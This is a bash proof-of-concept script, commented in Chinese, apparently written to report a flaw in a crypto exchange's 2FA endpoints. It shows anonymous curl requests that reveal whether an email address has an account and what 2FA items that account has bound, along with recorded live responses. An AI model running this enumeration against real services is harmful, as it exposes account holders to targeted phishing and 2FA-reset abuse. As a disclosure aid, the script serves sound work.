#!/usr/bin/env bash
# BITRADEX /v1/user/fa/* 匿名账号存在性 oracle —— 最小复现
# 用法: ./bitradex_fa_anon_account_enum.sh <不存在地址作阴性对照> [候选地址]
# 注意: 只探测授权范围内的地址；本脚本只读 GET。

HOST="${HOST:-https://www.bitradex.ai}"
NEG="${1:-probe19974@example.com}"
CAND="${2:-}"

hdrs=(
  -H 'Accept: application/json, text/plain, */*'
  -H 'device: web'
  -H 'tenant-id: 1'
  -H 'lang: en'
)

echo "== [1] 基线：pendingRecordCheck 无参（应 504 Parameter error，说明参数校验先于鉴权）"
curl -sS --max-time 30 "${hdrs[@]}" \
  "$HOST/v1/user/fa/reset/pendingRecordCheck" ; echo

echo "== [2] 阴性对照：user-items?email=$NEG（应 code=303 User does not exist）"
curl -sS --max-time 30 "${hdrs[@]}" \
  "$HOST/v1/user/fa/user-items?email=$NEG" ; echo

echo "== [3] 交叉确认：pendingRecordCheck?email=$NEG（同一 303）"
curl -sS --max-time 30 "${hdrs[@]}" \
  "$HOST/v1/user/fa/reset/pendingRecordCheck?email=$NEG" ; echo

echo "== [4] 同模块 POST 匿名可达业务校验层（应 405 申请理由不可为空;faResultId 不可为空）"
curl -sS --max-time 30 "${hdrs[@]}" -X POST \
  -H 'Content-Type: application/json' \
  --data '{"faResultId":"","faBizType":43}' \
  "$HOST/v1/user/fa/reset/resetGoogle" ; echo

if [ -n "$CAND" ]; then
  echo "== [5] 候选判定：$CAND"
  r=$(curl -sS --max-time 30 "${hdrs[@]}" "$HOST/v1/user/fa/user-items?email=$CAND")
  echo "$r"
  case "$r" in
    *'"code":303'*) echo "[-] 账号不存在（or code 303）";;
    *'"code":0'*)   echo "[+] 账号存在：data 即该账号 2FA 安全项（{type,bind} / {hasPending}）";;
    *)              echo "[?] 未识别回包，先人工确认是否限流/风控";;
  esac
fi

# ---------------------------------------------------------------------------
# 实测回包（2026-11-10 23:48-23:56 +08，匿名，无 token/cookie）
#
# GET /v1/user/fa/reset/pendingRecordCheck
#   HTTP/2 200  {"code":504,"msg":"Parameter error","msgInfo":{"template":"参数错误"},"ts":1794325734692}
#
# GET /v1/user/fa/user-items?email=probe19974@example.com
#   HTTP/2 200  {"code":303,"msg":"User does not exist","msgInfo":{"template":"用户不存在"},"ts":1794325847306}
#
# GET /v1/user/fa/reset/pendingRecordCheck?email=probe19974@example.com
#   HTTP/2 200  {"code":303,"msg":"User does not exist","msgInfo":{"template":"用户不存在"},"ts":1794325889890}
#
# POST /v1/user/fa/reset/resetGoogle  {"faResultId":"","faBizType":43}
#   HTTP/2 200  {"code":405,"msg":"申请理由不可为空;faResultId 不可为空","msgInfo":{"template":"申请理由不可为空;faResultId 不可为空"},"ts":1794326140713}
#
# 同主机对照（证明 401 机制真实存在、以上均为业务层回包）：
# POST /v1/user/msg/doSendCode  {}
#   HTTP/2 200  {"code":401,"msg":"Login expired, please retry","msgInfo":{"template":"Token expire."},"ts":1794326088650}
#
# 前端契约来源（参数名非猜测）：
#   _app-5ead0624c3422ea8.js 模块 41410：o="/v1/user/"
#   pages/account/resetFa-5f809d3ae6c4b0a9.js：t={}; t.email=ec / t.mobile=ec
#   user-items 返回 {type,bind} 数组；pendingRecordCheck 返回 {hasPending}
# ---------------------------------------------------------------------------
